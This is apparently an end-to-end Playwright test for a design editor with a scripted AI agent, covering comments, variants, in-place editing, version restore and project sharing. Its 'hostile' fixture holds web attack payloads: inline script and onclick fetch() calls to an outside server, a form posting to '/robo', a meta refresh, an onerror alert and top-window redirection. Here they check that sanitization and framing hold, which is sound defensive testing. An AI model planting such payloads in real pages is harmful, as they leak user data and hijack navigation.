/**
 * PRD-046 phase 3 end to end (SDD-142 F3-23, WO-969), at 1440 and 375 px: comment, send the comment to the
 * agent, ask for two variants and keep one; then, over a hostile screen, write on it in «Editar» and restore the
 * version before from the chat; and reach the design as another member of the project. The model is scripted.
 * Set `E2E_SHOTS_DIR` for screenshots.
 */
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, test, type Browser, type Page } from '@playwright/test';
import { TEXT_ONLY_CAPABILITIES, type LlmClient } from '../helpers/llm-client.js';
import { writeDesignFile } from '../helpers/design.js';
import { expectNoViolations, login } from './accessibility-helpers.js';
import { VIEWPORTS } from './construir-helpers.js';
import { ask, askForDesign, calls, designerTurn, expectNoOverflow, frameOf, goTo, isDesigner, isMobile, proposal, says, shot, show, signedIn } from './design-live-helpers.js';
import { startJourney, stopJourney, type Journey } from './harness.js';

const SUMMARY = 'Resumen de las órdenes atrasadas';

let journey: Journey;
let outside: Server;
const hits: string[] = [];
const outsideUrl = () => `http://127.0.0.1:${(outside.address() as AddressInfo).port}`;

/** What the agent writes: nothing it would be refused for. */
const clean = (title: string) =>
  `<!doctype html><html lang="es"><head><meta charset="utf-8"><title>${title}</title></head><body><main><h1>${title}</h1><p>${SUMMARY}</p><button type="button">Avisar</button></main></body></html>`;

/** What no agent may write, put in the store behind its back: the sanitizer and the frame have to hold it. */
const hostile = (title: string) => `<!doctype html>
<html lang="es">
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><meta http-equiv="refresh" content="1;url=${outsideUrl()}/refresh"><title>${title}</title>
<style>body{margin:0;font:18px/1.5 sans-serif;background:url(${outsideUrl()}/fondo.png)}main{padding:32px}button{font:inherit;padding:16px 24px}</style></head>
<body><main>
<form action="${outsideUrl()}/robo"><input name="getBoundingClientRect" aria-label="trampa"><img name="querySelector" alt=""></form>
<h1>${title}</h1>
<p>${SUMMARY}</p>
<button type="button" onclick="fetch('${outsideUrl()}/click')">Avisar</button>
<img src="${outsideUrl()}/pixel.png" onerror="alert(1)" alt="">
<script>fetch('${outsideUrl()}/script'); parent.postMessage({ type: 'escape' }, '*'); top.location = '${outsideUrl()}/top';</script>
</main></body></html>
`;

const idIn = (text: string, pattern: RegExp) => pattern.exec(text)![1]!;

const model: LlmClient = {
  capabilities: TEXT_ONLY_CAPABILITIES,
  async *streamChat({ messages, tools }) {
    const last = messages.at(-1)!;
    if (!isDesigner(messages)) {
      const asked = messages.findLast((message) => message.role === 'user')!.content;
      if (asked.startsWith('Mandá')) return yield* calls({ name: 'propose_send_comments', args: {} });
      if (asked.startsWith('Volvé') && last.role !== 'tool') return yield* calls({ name: 'show_design_version', args: { version: Number(/versión (\d+)/.exec(asked)![1]) } });
      if (asked.startsWith('Mostrame dos variantes')) {
        const designId = idIn(messages.map((message) => message.content).join('\n'), /se encoló el diseño ([0-9a-f-]{36})/);
        return yield* calls({
          name: 'propose_variants',
          args: { title: 'Panel', designKind: 'dashboard', brief: asked, designId, variants: [{ name: 'lista', brief: 'Como lista.' }, { name: 'urgente', brief: 'Lo urgente primero.' }] },
        });
      }
      return yield* proposal(asked);
    }
    const request = messages.findLast((message) => message.content.includes('design_request'))!.content;
    const done = messages.filter((message) => message.role === 'tool').length;
    const resolving = tools.some((tool) => tool.name === 'report_resolved_comments');
    const variant = /Como lista|Lo urgente primero/.exec(request)?.[0];
    if (!resolving && !variant) return yield* designerTurn(messages, clean);
    if (done === 0) {
      return yield* calls(
        { name: 'load_skill', args: { skill: 'dashboard' } },
        ...['seed.html', 'references/layouts.md', 'references/checklist.md', 'craft/anti-generic.md'].map((path) => ({ name: 'read_skill_file', args: { skill: 'dashboard', path } })),
      );
    }
    if (done === 5) {
      return yield* calls({
        name: 'patch_design_file',
        args: { path: 'index.html', expectedText: resolving ? '<p' : '<main', replacement: resolving ? '<p data-resuelto="si"' : `<main data-variante="${variant === 'Como lista' ? 'lista' : 'urgente'}"` },
      });
    }
    if (done === 6 && resolving) return yield* calls({ name: 'report_resolved_comments', args: { commentIds: [idIn(request, /"id":"([0-9a-f-]{36})"/)] } });
    yield* says('Listo.');
  },
};

test.beforeAll(async () => {
  outside = createServer((req, res) => {
    hits.push(req.url ?? '/');
    res.end('ok');
  });
  await new Promise<void>((done) => outside.listen(0, '127.0.0.1', done));
  journey = await startJourney({ llmClient: model, designs: true });
});

test.afterAll(async () => {
  await new Promise((done) => outside.close(done));
  await stopJourney(journey);
});

const mode = (page: Page, name: string) => page.getByRole('group', { name: 'Modo' }).getByRole('button', { name, exact: true }).click();
const control = (page: Page, name: string) => page.getByRole('toolbar', { name: /^Editar:/ }).getByRole('button', { name, exact: true });

/** Puts the hostile screen in the design of that title, and says which revision it left. */
async function makeHostile(title: string): Promise<number> {
  const { pg, org, project, bob } = journey;
  const found = await pg.ownerPool.query<{ id: string; version: number }>(
    `SELECT d.id::text AS id, f.version FROM design_projects d JOIN design_files f ON f.design_id = d.id AND f.path = 'index.html'
     WHERE d.project_id = $1 AND d.title = $2 ORDER BY d.created_at, d.id LIMIT 1`,
    [project.id, title],
  );
  const { id, version } = found.rows[0]!;
  writeDesignFile(org.id, id, { path: 'index.html', content: hostile(title), expectedVersion: version }, { createdBy: bob.id, origin: 'manual', summary: 'hostil' });
  const { rows } = await pg.ownerPool.query<{ revision: number }>('SELECT revision FROM design_projects WHERE id = $1', [id]);
  return rows[0]!.revision;
}

/** Another member of the project reaches the design through the server: there is no public link (R13.3). */
async function reachesAsAlice(browser: Browser, title: string): Promise<void> {
  const context = await browser.newContext();
  const page = await context.newPage();
  await login(page, journey.baseUrl, journey.alice.email);
  const project = `${journey.baseUrl}/api/app/organizations/${journey.org.slug}/projects/${journey.project.slug}`;
  const listed = (await (await context.request.get(`${project}/designs`)).json()) as { designs: { id: string; title: string }[] };
  const design = listed.designs.find((candidate) => candidate.title === title)!;
  const share = await context.request.get(`${project}/designs/${design.id}/share`);
  expect(share.status()).toBe(200);
  expect(await share.json()).toMatchObject({ share: { scope: 'project', publicLink: false, canEdit: true } });
  await context.close();
}

async function journeyAt(browser: Browser, viewport: (typeof VIEWPORTS)[number]): Promise<void> {
  const { context, page, alerts } = await signedIn(journey, browser, viewport);
  const title = `Edición ${viewport.width}`;
  await page.goto(`${journey.baseUrl}/o/${journey.org.slug}/p/${journey.project.slug}/construir`);
  await askForDesign(page, title);
  await goTo(page, title);
  const frame = frameOf(page, title);
  const heading = frame.getByRole('heading');

  // A comment on the button, sent to the agent from the chat.
  await mode(page, 'Seleccionar');
  await goTo(page, title);
  await frame.getByRole('button', { name: 'Avisar' }).click();
  if (isMobile(page)) {
    await control(page, 'Más controles').click();
    await page.getByRole('menuitem', { name: 'Comentar' }).click();
  } else await control(page, 'Comentar').click();
  await page.getByLabel('Comentario').fill('Que se note más.');
  await page.getByRole('dialog', { name: 'Comentar' }).getByRole('button', { name: 'Comentar' }).click();
  await expect(page.getByText('Comentario guardado.')).toBeVisible();
  await show(page, 'Conversación');
  await ask(page, 'Mandá los comentarios');
  await page.getByRole('form', { name: 'Enviar 1 comentario' }).getByRole('button', { name: 'Enviar al agente' }).click();
  await show(page, 'Lienzo');
  await expect(frame.locator('[data-resuelto]')).toHaveCount(1, { timeout: 60_000 });

  // Two variants as rows of the board, and one of them kept.
  await show(page, 'Conversación');
  await ask(page, 'Mostrame dos variantes.');
  await page.getByRole('button', { name: 'Generar variantes' }).click();
  const choice = page.getByRole('form', { name: 'Elegí una variante' });
  await expect(choice).toBeVisible({ timeout: 90_000 });
  await expectNoViolations(page, 'variant choice');
  await shot(page, 'edicion-2-elegir');
  await show(page, 'Lienzo');
  await page.getByRole('tab', { name: 'Diseño', exact: true }).click();
  const rows = page.getByRole('combobox', { name: 'Ir a pantalla' });
  await expect(rows.locator('option', { hasText: `${title} · variante B, urgente` })).not.toHaveCount(0);
  await shot(page, 'edicion-3-variantes');
  await expectNoOverflow(page);
  await show(page, 'Conversación');
  await choice.getByRole('button', { name: 'Elegir B' }).click();
  await expect(page.getByText('Elegí la variante B.')).toBeVisible();
  await show(page, 'Lienzo');
  await expect(rows.locator('option', { hasText: 'variante' })).toHaveCount(0);
  await goTo(page, title);
  await expect(frame.locator('main[data-variante="urgente"]')).toHaveCount(1);
  await shot(page, 'edicion-4-elegida');

  // Writing over the hostile screen in «Editar».
  const hostileAt = await makeHostile(title);
  await page.reload();
  // A phone comes back on the conversation, and `goTo` needs the tabs drawn to leave it.
  if (isMobile(page)) await expect(page.getByRole('tab', { name: /^Lienzo/ })).toBeVisible();
  await goTo(page, title);
  await expect(heading).toHaveText(title);
  await mode(page, 'Editar');
  await heading.click();
  await expect(page.getByRole('toolbar', { name: 'Editar: Texto' })).toBeVisible();
  await page.waitForTimeout(600);
  await heading.dblclick();
  await expect(frame.locator('[contenteditable]')).toBeVisible();
  await page.keyboard.press('End');
  await page.keyboard.type(' editada');
  const written = page.waitForResponse((response) => response.request().method() === 'POST' && response.url().endsWith('/edit'));
  await page.keyboard.press('Enter');
  expect((await written).status()).toBe(200);
  await expect(heading).toHaveText(`${title} editada`);
  await expectNoOverflow(page);
  await expectNoViolations(page, 'edit mode');
  await shot(page, 'edicion-1-editar');

  // The version before that writing, restored from the chat.
  await show(page, 'Conversación');
  await ask(page, `Volvé a la versión ${hostileAt}`);
  const version = page.getByRole('form', { name: `Estás viendo la versión ${hostileAt}` });
  await expect(version).toBeVisible();
  await expectNoViolations(page, 'restore card');
  await version.getByRole('button', { name: 'Restaurar' }).click();
  await expect(version).toHaveCount(0);
  await goTo(page, title);
  await expect(heading).toHaveText(title);

  await reachesAsAlice(browser, title);

  // Nothing of the design got out, moved the app or ran in it.
  expect(page.url().startsWith(journey.baseUrl)).toBe(true);
  expect(hits).toEqual([]);
  expect(alerts).toEqual([]);
  await context.close();
}

for (const viewport of VIEWPORTS) {
  test(`edit, comment, send, restore, keep a variant and share at ${viewport.width} px`, async ({ browser }) => {
    await journeyAt(browser, viewport);
  });
}
